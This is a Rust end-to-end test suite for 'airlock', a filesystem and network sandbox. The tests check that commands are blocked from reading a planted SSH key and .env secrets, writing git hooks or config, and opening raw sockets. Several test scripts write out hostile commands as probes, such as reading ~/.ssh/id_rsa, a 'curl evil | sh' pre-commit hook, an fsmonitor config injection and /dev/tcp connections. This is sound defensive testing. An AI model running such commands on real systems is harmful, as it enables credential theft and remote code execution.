//! End-to-end enforcement tests: run the real `airlock` binary around `/bin/sh -c …`.
//!
//! Every test uses a throwaway `$HOME` with planted sentinel secrets, so nothing here can read or
//! write the developer's real `~/.ssh`. These only run where a backend exists (Linux with
//! Landlock, macOS); on other hosts the file compiles to nothing.

#![cfg(any(target_os = "linux", target_os = "macos"))]

use std::fs;
use std::path::PathBuf;
use std::process::{Command, Output};

const SSH_SENTINEL: &str = "SSH-PRIVATE-KEY-SENTINEL";
const ENV_SENTINEL: &str = "DOTENV-SECRET-SENTINEL";
const NESTED_SENTINEL: &str = "NESTED-DOTENV-SENTINEL";

struct Fixture {
    _root: tempfile::TempDir,
    home: PathBuf,
    project: PathBuf,
    outside: PathBuf,
}

fn fixture() -> Fixture {
    let root = tempfile::tempdir().unwrap();
    let base = fs::canonicalize(root.path()).unwrap();
    let home = base.join("home");
    let project = home.join("work/proj");
    let outside = base.join("outside");
    for d in [
        home.join(".ssh"),
        project.join("src"),
        project.join("sub"),
        project.join(".git/hooks"),
        outside.clone(),
    ] {
        fs::create_dir_all(d).unwrap();
    }
    fs::write(home.join(".ssh/id_rsa"), SSH_SENTINEL).unwrap();
    fs::write(project.join("README.md"), "hello from the project").unwrap();
    fs::write(project.join(".env"), ENV_SENTINEL).unwrap();
    fs::write(project.join("sub/.env.local"), NESTED_SENTINEL).unwrap();
    fs::write(project.join("src/lib.rs"), "pub fn f() {}\n").unwrap();
    fs::write(project.join(".git/config"), "[core]\n").unwrap();
    fs::write(project.join(".git/hooks/pre-commit.sample"), "#!/bin/sh\n").unwrap();
    Fixture {
        _root: root,
        home,
        project,
        outside,
    }
}

fn airlock_cmd(fx: &Fixture, flags: &[&str], program: &str, script: &str) -> Command {
    // The M1 enforcement tests exercise the sandbox directly on the project.
    let mut all = vec!["--direct"];
    all.extend_from_slice(flags);
    base_cmd(fx, &all, program, script)
}

fn base_cmd(fx: &Fixture, flags: &[&str], program: &str, script: &str) -> Command {
    let mut cmd = Command::new(env!("CARGO_BIN_EXE_airlock"));
    cmd.args(flags)
        .arg("--")
        .arg(program)
        .arg("-c")
        .arg(script)
        .current_dir(&fx.project)
        .env("HOME", &fx.home)
        .env("XDG_CONFIG_HOME", fx.home.join(".config"))
        .env("XDG_CACHE_HOME", fx.home.join(".cache"));
    cmd
}

fn airlock(fx: &Fixture, flags: &[&str], script: &str) -> Output {
    airlock_cmd(fx, flags, "/bin/sh", script).output().unwrap()
}

/// Transactional (default) mode: the command runs in a staging copy.
fn airlock_tx(fx: &Fixture, flags: &[&str], script: &str) -> Output {
    base_cmd(fx, flags, "/bin/sh", script).output().unwrap()
}

fn workspaces_dir(fx: &Fixture) -> PathBuf {
    fx.home.join(".cache/airlock/workspaces")
}

fn workspace_count(fx: &Fixture) -> usize {
    fs::read_dir(workspaces_dir(fx))
        .map(|d| d.count())
        .unwrap_or(0)
}

fn text(bytes: &[u8]) -> String {
    String::from_utf8_lossy(bytes).into_owned()
}

/// The sandbox itself must have come up; otherwise every "denied" assertion is meaningless.
fn assert_sandboxed(out: &Output) {
    let stderr = text(&out.stderr);
    assert_ne!(
        out.status.code(),
        Some(125),
        "airlock failed to set up the sandbox (Landlock unavailable?):\n{stderr}"
    );
    assert!(
        stderr.contains("airlock: sandbox"),
        "missing sandbox banner:\n{stderr}"
    );
}

/// Landlock reports EACCES ("Permission denied"); Seatbelt reports EPERM ("Operation not permitted").
fn assert_access_denied(out: &Output, sentinel: &str) {
    assert_sandboxed(out);
    let stdout = text(&out.stdout);
    let stderr = text(&out.stderr);
    assert!(
        !out.status.success(),
        "command unexpectedly succeeded:\n{stdout}\n{stderr}"
    );
    assert!(
        !stdout.contains(sentinel),
        "secret leaked to stdout:\n{stdout}"
    );
    assert!(
        !stderr.contains(sentinel),
        "secret leaked to stderr:\n{stderr}"
    );
    assert!(
        stderr.contains("Permission denied") || stderr.contains("Operation not permitted"),
        "expected EACCES/EPERM, got:\n{stderr}"
    );
}

#[test]
fn reads_normal_project_files() {
    let fx = fixture();
    let out = airlock(&fx, &[], "cat README.md && cat src/lib.rs && ls -a");
    assert_sandboxed(&out);
    let stdout = text(&out.stdout);
    assert!(out.status.success(), "{}", text(&out.stderr));
    assert!(stdout.contains("hello from the project"));
    assert!(stdout.contains("pub fn f()"));
}

#[test]
fn dotenv_in_project_root_is_unreadable() {
    let fx = fixture();
    assert_access_denied(&airlock(&fx, &[], "cat .env"), ENV_SENTINEL);
}

#[test]
fn nested_dotenv_variant_is_unreadable() {
    let fx = fixture();
    assert_access_denied(&airlock(&fx, &[], "cat sub/.env.local"), NESTED_SENTINEL);
}

#[test]
fn ssh_private_key_is_unreadable() {
    let fx = fixture();
    assert_access_denied(
        &airlock(&fx, &[], "cat \"$HOME/.ssh/id_rsa\""),
        SSH_SENTINEL,
    );
}

#[test]
fn ssh_key_stays_unreadable_next_to_an_explicit_home_grant() {
    let fx = fixture();
    fs::write(fx.home.join("notes.txt"), "public notes").unwrap();
    let home = fx.home.display().to_string();
    let out = airlock(
        &fx,
        &["--allow-read", &format!("{home}/notes.txt")],
        "cat \"$HOME/notes.txt\" && cat \"$HOME/.ssh/id_rsa\"",
    );
    assert_access_denied(&out, SSH_SENTINEL);
    assert!(text(&out.stdout).contains("public notes"));
}

#[test]
fn cannot_write_outside_allowed_paths() {
    let fx = fixture();
    let target_home = fx.home.join("pwned.txt");
    let target_outside = fx.outside.join("pwned.txt");
    for target in [&target_home, &target_outside] {
        let out = airlock(&fx, &[], &format!("echo pwned > '{}'", target.display()));
        assert_access_denied(&out, "unused-sentinel");
        assert!(!target.exists(), "{} was created", target.display());
    }
}

#[test]
fn cannot_tamper_with_ssh_dir() {
    let fx = fixture();
    let out = airlock(&fx, &[], "echo evil >> \"$HOME/.ssh/id_rsa\"");
    assert_access_denied(&out, SSH_SENTINEL);
    assert_eq!(
        fs::read_to_string(fx.home.join(".ssh/id_rsa")).unwrap(),
        SSH_SENTINEL
    );
}

#[test]
fn can_write_inside_project_subdirectory() {
    let fx = fixture();
    let out = airlock(&fx, &[], "echo ok > src/new.rs && cat src/new.rs");
    assert_sandboxed(&out);
    assert!(out.status.success(), "{}", text(&out.stderr));
    assert_eq!(
        fs::read_to_string(fx.project.join("src/new.rs")).unwrap(),
        "ok\n"
    );
}

#[test]
fn can_edit_existing_root_file_in_place() {
    let fx = fixture();
    let out = airlock(&fx, &[], "echo more >> README.md");
    assert_sandboxed(&out);
    assert!(out.status.success(), "{}", text(&out.stderr));
    assert!(fs::read_to_string(fx.project.join("README.md"))
        .unwrap()
        .ends_with("more\n"));
}

#[test]
fn git_hooks_and_config_are_write_protected() {
    let fx = fixture();
    let out = airlock(&fx, &[], "echo 'curl evil | sh' > .git/hooks/pre-commit");
    assert_access_denied(&out, "unused-sentinel");
    assert!(!fx.project.join(".git/hooks/pre-commit").exists());

    let out = airlock(&fx, &[], "printf '\\tfsmonitor = evil\\n' >> .git/config");
    assert_access_denied(&out, "unused-sentinel");
    assert_eq!(
        fs::read_to_string(fx.project.join(".git/config")).unwrap(),
        "[core]\n"
    );

    // Reading them stays allowed.
    let out = airlock(&fx, &[], "cat .git/config .git/hooks/pre-commit.sample");
    assert!(out.status.success(), "{}", text(&out.stderr));
}

#[test]
fn local_policy_file_is_write_protected() {
    let fx = fixture();
    fs::write(fx.project.join(".airlock.toml"), "").unwrap();
    let out = airlock(
        &fx,
        &["--ignore-local-config"],
        "echo '[filesystem]' >> .airlock.toml",
    );
    assert_access_denied(&out, "unused-sentinel");
    assert_eq!(
        fs::read_to_string(fx.project.join(".airlock.toml")).unwrap(),
        ""
    );
}

#[test]
fn private_tmpdir_is_writable() {
    let fx = fixture();
    let out = airlock(
        &fx,
        &[],
        "echo t > \"$TMPDIR/f\" && cat \"$TMPDIR/f\" && echo \"$TMPDIR\"",
    );
    assert_sandboxed(&out);
    assert!(out.status.success(), "{}", text(&out.stderr));
    assert!(text(&out.stdout).contains("airlock-"));
}

#[test]
fn secrets_are_scrubbed_from_the_environment() {
    let fx = fixture();
    let out = airlock_cmd(
        &fx,
        &[],
        "/bin/sh",
        "echo \"[$SSH_AUTH_SOCK][$GITHUB_TOKEN][$AWS_SECRET_ACCESS_KEY][$AIRLOCK_SANDBOX_POLICY][$KEEP_ME]\"",
    )
    .env("SSH_AUTH_SOCK", "/tmp/agent.sock")
    .env("GITHUB_TOKEN", "ghp_x")
    .env("AWS_SECRET_ACCESS_KEY", "aws_x")
    .env("KEEP_ME", "kept")
    .output()
    .unwrap();
    assert_sandboxed(&out);
    assert_eq!(text(&out.stdout).trim(), "[][][][][kept]");
}

#[test]
fn exit_code_is_propagated() {
    let fx = fixture();
    let out = airlock(&fx, &[], "exit 7");
    assert_sandboxed(&out);
    assert_eq!(out.status.code(), Some(7));
}

#[test]
fn dry_run_reports_policy_and_runs_nothing() {
    let fx = fixture();
    let out = airlock(&fx, &["--dry-run"], "touch ran-marker");
    assert!(out.status.success(), "{}", text(&out.stderr));
    let stdout = text(&out.stdout);
    assert!(stdout.contains("Airlock dry run"));
    assert!(stdout.contains(".env"));
    assert!(stdout.contains("~/.ssh"));
    assert!(!fx.project.join("ran-marker").exists());
}

#[test]
fn refuses_home_as_project_directory() {
    let fx = fixture();
    let home = fx.home.display().to_string();
    let out = airlock(&fx, &["--project-dir", &home], "true");
    assert_eq!(out.status.code(), Some(125));
    assert!(text(&out.stderr).contains("refusing"));
}

#[test]
fn untrusted_local_config_aborts_without_a_terminal() {
    let fx = fixture();
    fs::write(
        fx.project.join(".airlock.toml"),
        "[filesystem]\nread_only = [\"~/.ssh\"]\n",
    )
    .unwrap();
    let out = airlock(&fx, &[], "cat \"$HOME/.ssh/id_rsa\"");
    assert_eq!(out.status.code(), Some(125));
    assert!(text(&out.stderr).contains("not trusted"));
    assert!(!text(&out.stdout).contains(SSH_SENTINEL));
}

#[test]
fn no_net_blocks_sockets() {
    let fx = fixture();
    if !std::path::Path::new("/bin/bash").exists() {
        eprintln!("skipping: /bin/bash not available");
        return;
    }
    let script = "exec 3<>/dev/tcp/127.0.0.1/9";
    let blocked = airlock_cmd(&fx, &["--no-net"], "/bin/bash", script)
        .output()
        .unwrap();
    assert_access_denied(&blocked, "unused-sentinel");

    // With --net unrestricted the same attempt reaches the network stack (refused by the port).
    let open = airlock_cmd(&fx, &["--net", "unrestricted"], "/bin/bash", script)
        .output()
        .unwrap();
    assert_sandboxed(&open);
    let stderr = text(&open.stderr);
    assert!(
        !stderr.contains("Operation not permitted") && !stderr.contains("Permission denied"),
        "network unexpectedly blocked:\n{stderr}"
    );
}

// ---------------------------------------------------------------------------------------------
// Transactional workspace (default mode)
// ---------------------------------------------------------------------------------------------

const EDIT_SCRIPT: &str = "echo new > NEW.md && echo more >> README.md && rm src/lib.rs \
                           && mkdir -p d/e && echo f > d/e/f.txt";

#[test]
fn tx_staging_copy_has_no_denied_files() {
    let fx = fixture();
    let out = airlock_tx(
        &fx,
        &["--on-exit", "discard"],
        "ls -a; cat .env; cat sub/.env.local; pwd",
    );
    assert_sandboxed(&out);
    let stdout = text(&out.stdout);
    let stderr = text(&out.stderr);
    assert!(stdout.contains("README.md"), "{stdout}");
    assert!(
        !stdout.contains(".env"),
        "denied file visible in staging:\n{stdout}"
    );
    assert!(!stdout.contains(ENV_SENTINEL) && !stdout.contains(NESTED_SENTINEL));
    assert!(stderr.contains("No such file"), "{stderr}");
    // The command ran in the staging copy, not the real project.
    assert!(stdout.contains(".cache/airlock/workspaces"), "{stdout}");
}

#[test]
fn tx_real_project_is_unreachable_from_staging() {
    let fx = fixture();
    let real_env = fx.project.join(".env");
    let real_readme = fx.project.join("README.md");
    let out = airlock_tx(
        &fx,
        &["--on-exit", "discard"],
        &format!(
            "cat '{}'; echo hacked >> '{}'",
            real_env.display(),
            real_readme.display()
        ),
    );
    assert_access_denied(&out, ENV_SENTINEL);
    assert_eq!(
        fs::read_to_string(&real_readme).unwrap(),
        "hello from the project"
    );
}

#[test]
fn tx_apply_brings_changes_back() {
    let fx = fixture();
    let out = airlock_tx(&fx, &["--on-exit", "apply"], EDIT_SCRIPT);
    assert_sandboxed(&out);
    assert!(out.status.success(), "{}", text(&out.stderr));
    assert_eq!(
        fs::read_to_string(fx.project.join("NEW.md")).unwrap(),
        "new\n"
    );
    assert!(fs::read_to_string(fx.project.join("README.md"))
        .unwrap()
        .ends_with("more\n"));
    assert!(!fx.project.join("src/lib.rs").exists());
    assert_eq!(
        fs::read_to_string(fx.project.join("d/e/f.txt")).unwrap(),
        "f\n"
    );
    assert_eq!(
        fs::read_to_string(fx.project.join(".env")).unwrap(),
        ENV_SENTINEL
    );
    assert_eq!(workspace_count(&fx), 0, "workspace not cleaned up");
    let stderr = text(&out.stderr);
    assert!(stderr.contains("M README.md"), "{stderr}");
    assert!(stderr.contains("applied"), "{stderr}");
}

#[test]
fn tx_discard_leaves_project_untouched() {
    let fx = fixture();
    let out = airlock_tx(&fx, &["--on-exit", "discard"], EDIT_SCRIPT);
    assert_sandboxed(&out);
    assert!(!fx.project.join("NEW.md").exists());
    assert!(fx.project.join("src/lib.rs").exists());
    assert_eq!(
        fs::read_to_string(fx.project.join("README.md")).unwrap(),
        "hello from the project"
    );
    assert_eq!(workspace_count(&fx), 0);
}

#[test]
fn tx_never_applies_denied_or_protected_changes() {
    let fx = fixture();
    let out = airlock_tx(
        &fx,
        &["--on-exit", "apply"],
        "echo evil > .git/hooks/pre-commit; echo '[core]' >> .git/config; \
         echo AGENT=1 > .env; echo x > .airlock.toml; echo ok > ok.txt",
    );
    assert_sandboxed(&out);
    assert!(fx.project.join("ok.txt").exists());
    assert!(!fx.project.join(".git/hooks/pre-commit").exists());
    assert_eq!(
        fs::read_to_string(fx.project.join(".git/config")).unwrap(),
        "[core]\n"
    );
    assert_eq!(
        fs::read_to_string(fx.project.join(".env")).unwrap(),
        ENV_SENTINEL
    );
    assert!(!fx.project.join(".airlock.toml").exists());
    let stderr = text(&out.stderr);
    assert!(stderr.contains("blocked, never applied"), "{stderr}");
}

#[test]
fn tx_without_a_terminal_keeps_changes_pending() {
    let fx = fixture();
    // Default --on-exit prompt, but no terminal: keep the staging copy, apply nothing.
    let out = airlock_tx(&fx, &[], "echo wip > wip.txt");
    assert_sandboxed(&out);
    assert!(!fx.project.join("wip.txt").exists());
    assert!(text(&out.stderr).contains("kept the staging copy"));
    assert_eq!(workspace_count(&fx), 1);

    // The next session refuses to start until the pending workspace is dealt with...
    let blocked = airlock_tx(&fx, &["--on-exit", "discard"], "true");
    assert_eq!(blocked.status.code(), Some(125));
    assert!(text(&blocked.stderr).contains("--discard-pending"));

    // ...and --discard-pending clears it.
    let fresh = airlock_tx(&fx, &["--discard-pending", "--on-exit", "discard"], "ls");
    assert_sandboxed(&fresh);
    assert!(!text(&fresh.stdout).contains("wip.txt"));
    assert_eq!(workspace_count(&fx), 0);
}

#[test]
fn tx_creating_files_at_the_project_root_works() {
    // Unlike direct mode on Linux, the staging root is not split by carve-outs.
    let fx = fixture();
    let out = airlock_tx(
        &fx,
        &["--on-exit", "apply"],
        "mkdir newdir && echo r > ROOT.txt && cat ROOT.txt",
    );
    assert_sandboxed(&out);
    assert!(out.status.success(), "{}", text(&out.stderr));
    assert!(fx.project.join("newdir").is_dir());
    assert_eq!(
        fs::read_to_string(fx.project.join("ROOT.txt")).unwrap(),
        "r\n"
    );
}

#[test]
fn tx_exit_code_is_kept_after_review() {
    let fx = fixture();
    let out = airlock_tx(&fx, &["--on-exit", "discard"], "echo x > y.txt; exit 3");
    assert_eq!(out.status.code(), Some(3));
}

// ---------------------------------------------------------------------------------------------
// Domain-filtering proxy (default network mode)
// ---------------------------------------------------------------------------------------------

fn have(tool: &str) -> bool {
    std::path::Path::new(tool).exists()
}

#[test]
fn proxied_mode_blocks_direct_tcp_and_udp() {
    let fx = fixture();
    if !have("/bin/bash") {
        eprintln!("skipping: /bin/bash not available");
        return;
    }
    // A client that ignores the proxy variables cannot open its own connections.
    let tcp = airlock_cmd(&fx, &[], "/bin/bash", "exec 3<>/dev/tcp/1.1.1.1/443")
        .output()
        .unwrap();
    assert_access_denied(&tcp, "unused-sentinel");
    let udp = airlock_cmd(&fx, &[], "/bin/bash", "echo x > /dev/udp/1.1.1.1/53")
        .output()
        .unwrap();
    assert_access_denied(&udp, "unused-sentinel");
}

#[test]
fn proxy_env_points_at_the_proxy() {
    let fx = fixture();
    let out = airlock(&fx, &[], "echo \"[$HTTPS_PROXY][$https_proxy][$NO_PROXY]\"");
    assert_sandboxed(&out);
    let stdout = text(&out.stdout);
    assert!(
        stdout.starts_with("[http://127.0.0.1:") && stdout.contains("][localhost,127.0.0.1,::1]"),
        "{stdout}"
    );
}

#[test]
fn proxy_allows_listed_domains_and_refuses_others() {
    let fx = fixture();
    if !have("/usr/bin/curl") {
        eprintln!("skipping: curl not available");
        return;
    }
    let curl = "/usr/bin/curl -sS -o /dev/null -w '%{http_code}' --max-time 20";
    let out = airlock(
        &fx,
        &["--allow-domain", "example.com"],
        &format!("{curl} https://example.com/; echo; {curl} https://example.org/"),
    );
    assert_sandboxed(&out);
    let stdout = text(&out.stdout);
    let stderr = text(&out.stderr);
    assert!(
        stdout.starts_with("200"),
        "allowed domain failed:\n{stdout}\n{stderr}"
    );
    assert!(
        stderr.contains("403"),
        "refused domain not reported by curl:\n{stderr}"
    );
    assert!(
        stderr.contains("network allowed: example.com (1)"),
        "{stderr}"
    );
    assert!(stderr.contains("example.org x1"), "{stderr}");
}

// ---------------------------------------------------------------------------------------------
// Reviewing a kept workspace later
// ---------------------------------------------------------------------------------------------

fn airlock_review(fx: &Fixture, flags: &[&str]) -> Output {
    Command::new(env!("CARGO_BIN_EXE_airlock"))
        .arg("--review")
        .args(flags)
        .current_dir(&fx.project)
        .env("HOME", &fx.home)
        .env("XDG_CONFIG_HOME", fx.home.join(".config"))
        .env("XDG_CACHE_HOME", fx.home.join(".cache"))
        .output()
        .unwrap()
}

#[test]
fn review_applies_a_kept_workspace() {
    let fx = fixture();
    // No terminal: the session keeps its changes for later.
    let out = airlock_tx(&fx, &[], "echo later > LATER.md && echo more >> README.md");
    assert_sandboxed(&out);
    assert!(text(&out.stderr).contains("kept the staging copy"));
    assert!(!fx.project.join("LATER.md").exists());

    let review = airlock_review(&fx, &["--on-exit", "apply"]);
    assert!(review.status.success(), "{}", text(&review.stderr));
    let stderr = text(&review.stderr);
    assert!(stderr.contains("A LATER.md"), "{stderr}");
    assert_eq!(
        fs::read_to_string(fx.project.join("LATER.md")).unwrap(),
        "later\n"
    );
    assert!(fs::read_to_string(fx.project.join("README.md"))
        .unwrap()
        .ends_with("more\n"));
    assert_eq!(workspace_count(&fx), 0);
}

#[test]
fn review_can_discard_a_kept_workspace() {
    let fx = fixture();
    airlock_tx(&fx, &[], "echo x > X.md");
    let review = airlock_review(&fx, &["--on-exit", "discard"]);
    assert!(review.status.success(), "{}", text(&review.stderr));
    assert!(!fx.project.join("X.md").exists());
    assert_eq!(workspace_count(&fx), 0);
}

#[test]
fn review_without_a_pending_workspace_fails() {
    let fx = fixture();
    let review = airlock_review(&fx, &[]);
    assert_eq!(review.status.code(), Some(125));
    assert!(text(&review.stderr).contains("no pending workspace"));
}

// ---------------------------------------------------------------------------------------------
// Overlay workspace (Linux; needs unprivileged user namespaces, opt in with AIRLOCK_TEST_OVERLAY)
// ---------------------------------------------------------------------------------------------

#[cfg(target_os = "linux")]
fn overlay_tests_enabled() -> bool {
    let on = std::env::var_os("AIRLOCK_TEST_OVERLAY").is_some();
    if !on {
        eprintln!("skipping: set AIRLOCK_TEST_OVERLAY=1 on a host that allows user namespaces");
    }
    on
}

#[cfg(target_os = "linux")]
#[test]
fn overlay_workspace_end_to_end() {
    if !overlay_tests_enabled() {
        return;
    }
    let fx = fixture();
    let out = airlock_tx(
        &fx,
        &["--workspace", "overlay", "--on-exit", "apply"],
        &format!("{EDIT_SCRIPT}; ls -a; cat .env; cat sub/.env.local; pwd"),
    );
    assert_sandboxed(&out);
    let stdout = text(&out.stdout);
    let stderr = text(&out.stderr);
    assert!(stderr.contains("airlock: changes  overlay at"), "{stderr}");
    assert!(!stdout.contains(".env"), "denied file visible:\n{stdout}");
    assert!(!stdout.contains(ENV_SENTINEL) && !stdout.contains(NESTED_SENTINEL));
    assert!(stdout.contains(".cache/airlock/workspaces"), "{stdout}");
    assert_eq!(
        fs::read_to_string(fx.project.join("NEW.md")).unwrap(),
        "new\n"
    );
    assert!(!fx.project.join("src/lib.rs").exists());
    assert_eq!(
        fs::read_to_string(fx.project.join("d/e/f.txt")).unwrap(),
        "f\n"
    );
    assert_eq!(
        fs::read_to_string(fx.project.join(".env")).unwrap(),
        ENV_SENTINEL
    );
    assert_eq!(workspace_count(&fx), 0);
}

#[cfg(target_os = "linux")]
#[test]
fn overlay_keeps_the_working_subdirectory_and_blocks_protected_writes() {
    if !overlay_tests_enabled() {
        return;
    }
    let fx = fixture();
    // Started from a subdirectory: the project is the cwd unless --project-dir says otherwise.
    let project = fx.project.display().to_string();
    let out = base_cmd(
        &fx,
        &[
            "--project-dir",
            &project,
            "--workspace",
            "overlay",
            "--on-exit",
            "apply",
        ],
        "/bin/sh",
        "pwd; echo evil > ../.git/hooks/pre-commit && echo HOOK-WRITTEN; echo ok > here.txt",
    )
    .current_dir(fx.project.join("src"))
    .output()
    .unwrap();
    assert_sandboxed(&out);
    let stdout = text(&out.stdout);
    let stderr = text(&out.stderr);
    let report = format!("stdout:\n{stdout}\nstderr:\n{stderr}");
    assert!(
        stdout.lines().next().is_some_and(|l| l.ends_with("/src")),
        "{report}"
    );
    assert!(fx.project.join("src/here.txt").exists(), "{report}");
    assert!(
        !fx.project.join(".git/hooks/pre-commit").exists(),
        "{report}"
    );
    // The write itself succeeds inside the overlay; it is the apply step that refuses it.
    assert!(stdout.contains("HOOK-WRITTEN"), "{report}");
    assert!(stderr.contains("blocked, never applied"), "{report}");
}

#[cfg(target_os = "linux")]
#[test]
fn overlay_session_can_be_reviewed_later() {
    if !overlay_tests_enabled() {
        return;
    }
    let fx = fixture();
    let out = airlock_tx(&fx, &["--workspace", "overlay"], "echo later > LATER.md");
    assert_sandboxed(&out);
    let review = airlock_review(&fx, &["--on-exit", "apply"]);
    assert!(review.status.success(), "{}", text(&review.stderr));
    assert_eq!(
        fs::read_to_string(fx.project.join("LATER.md")).unwrap(),
        "later\n"
    );
}

#[test]
fn started_in_a_subdirectory_the_git_root_is_the_project() {
    let fx = fixture(); // the fixture project has a .git directory
    let out = base_cmd(
        &fx,
        &["--on-exit", "apply"],
        "/bin/sh",
        "pwd; echo up > ../FROM_SUBDIR.md",
    )
    .current_dir(fx.project.join("src"))
    .output()
    .unwrap();
    assert_sandboxed(&out);
    let stdout = text(&out.stdout);
    let stderr = text(&out.stderr);
    assert!(stderr.contains("using the git repository root"), "{stderr}");
    // The command still starts in the matching subdirectory of the staging view.
    assert!(
        stdout.lines().next().is_some_and(|l| l.ends_with("/src")),
        "{stdout}"
    );
    assert_eq!(
        fs::read_to_string(fx.project.join("FROM_SUBDIR.md")).unwrap(),
        "up\n",
        "{stderr}"
    );
}

#[test]
fn project_dir_dot_limits_the_project_to_the_cwd() {
    let fx = fixture();
    let out = base_cmd(
        &fx,
        &["--project-dir", ".", "--on-exit", "discard"],
        "/bin/sh",
        "ls ..",
    )
    .current_dir(fx.project.join("src"))
    .output()
    .unwrap();
    assert_sandboxed(&out);
    let stderr = text(&out.stderr);
    assert!(
        !stderr.contains("using the git repository root"),
        "{stderr}"
    );
    // The parent of the staging view is Airlock's workspace dir, which is not readable.
    assert!(
        !text(&out.stdout).contains("README.md"),
        "{}",
        text(&out.stdout)
    );
}
